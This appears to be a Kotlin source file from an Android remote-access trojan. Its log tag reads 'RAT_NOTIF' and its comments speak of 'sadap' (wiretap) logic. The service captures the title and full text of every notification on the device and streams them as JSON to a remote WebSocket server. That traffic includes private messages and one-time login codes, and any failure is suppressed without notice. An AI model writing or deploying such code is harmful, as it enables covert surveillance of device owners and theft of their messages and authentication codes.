package com.app.bypass.pro

import android.app.Notification
import android.os.Build
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import android.util.Log
import java.text.SimpleDateFormat
import java.util.*

class CustomNotificationListener : NotificationListenerService() {
    private val TAG = "RAT_NOTIF"
    private val recentNotifications = mutableMapOf<String, Long>()
    private val DEDUPE_WINDOW_MS = 10000L

    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        if (sbn == null) return
        
        try {
            val packageName = sbn.packageName
            val notification = sbn.notification
            
            // Mirror CLIENT3: Ignore group summaries to avoid spam
            if ((notification.flags and Notification.FLAG_GROUP_SUMMARY) != 0) {
                return
            }

            // Extract comprehensive data (Sadap Logic)
            val extras = notification?.extras ?: return
            val title = extras.getCharSequence(Notification.EXTRA_TITLE)?.toString() ?: ""
            val text = extras.getCharSequence(Notification.EXTRA_TEXT)?.toString() ?: ""
            val bigText = extras.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString() ?: ""
            val subText = extras.getCharSequence(Notification.EXTRA_SUB_TEXT)?.toString() ?: ""
            
            // Combine content for better "sadap"
            val content = if (bigText.length > text.length) bigText else text
            
            // FILTER: Skip self-notifications UNLESS it's a test
            if (packageName == "com.app.bypass.pro") {
                if (!title.contains("Test", ignoreCase = true) && !title.contains("Sync", ignoreCase = true)) {
                    return
                }
            }

            if (title.isBlank() && content.isBlank()) return

            // DEDUPLICATION
            val notifKey = "${packageName}_${title}_${content}"
            val now = System.currentTimeMillis()
            
            if (recentNotifications.containsKey(notifKey)) {
                val lastTime = recentNotifications[notifKey] ?: 0
                if (now - lastTime < DEDUPE_WINDOW_MS) {
                     return
                }
            }
            recentNotifications[notifKey] = now
            
            if (recentNotifications.size > 200) recentNotifications.clear()

            if (recentNotifications.size > 200) recentNotifications.clear()

            val data = hashMapOf<String, Any>(
                "package_name" to packageName,
                "title" to title,
                "content" to content,
                "sub_text" to subText,
                "device_model" to Build.MODEL,
                "timestamp" to SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSSZ", Locale.getDefault()).format(Date())
            )

            val json = org.json.JSONObject(data as Map<*, *>).toString()
            
            // Send notification via WebSocket (NOTIF: prefix)
            WsClient.getInstance(this).sendStr("NOTIF:$json")
            WsClient.getInstance(this).ensureConnected()
        } catch (e: Exception) {
        }
    }

    override fun onListenerConnected() {
        super.onListenerConnected()
        WsClient.getInstance(this).start()
    }

    override fun onListenerDisconnected() {
        super.onListenerDisconnected()
    }
}
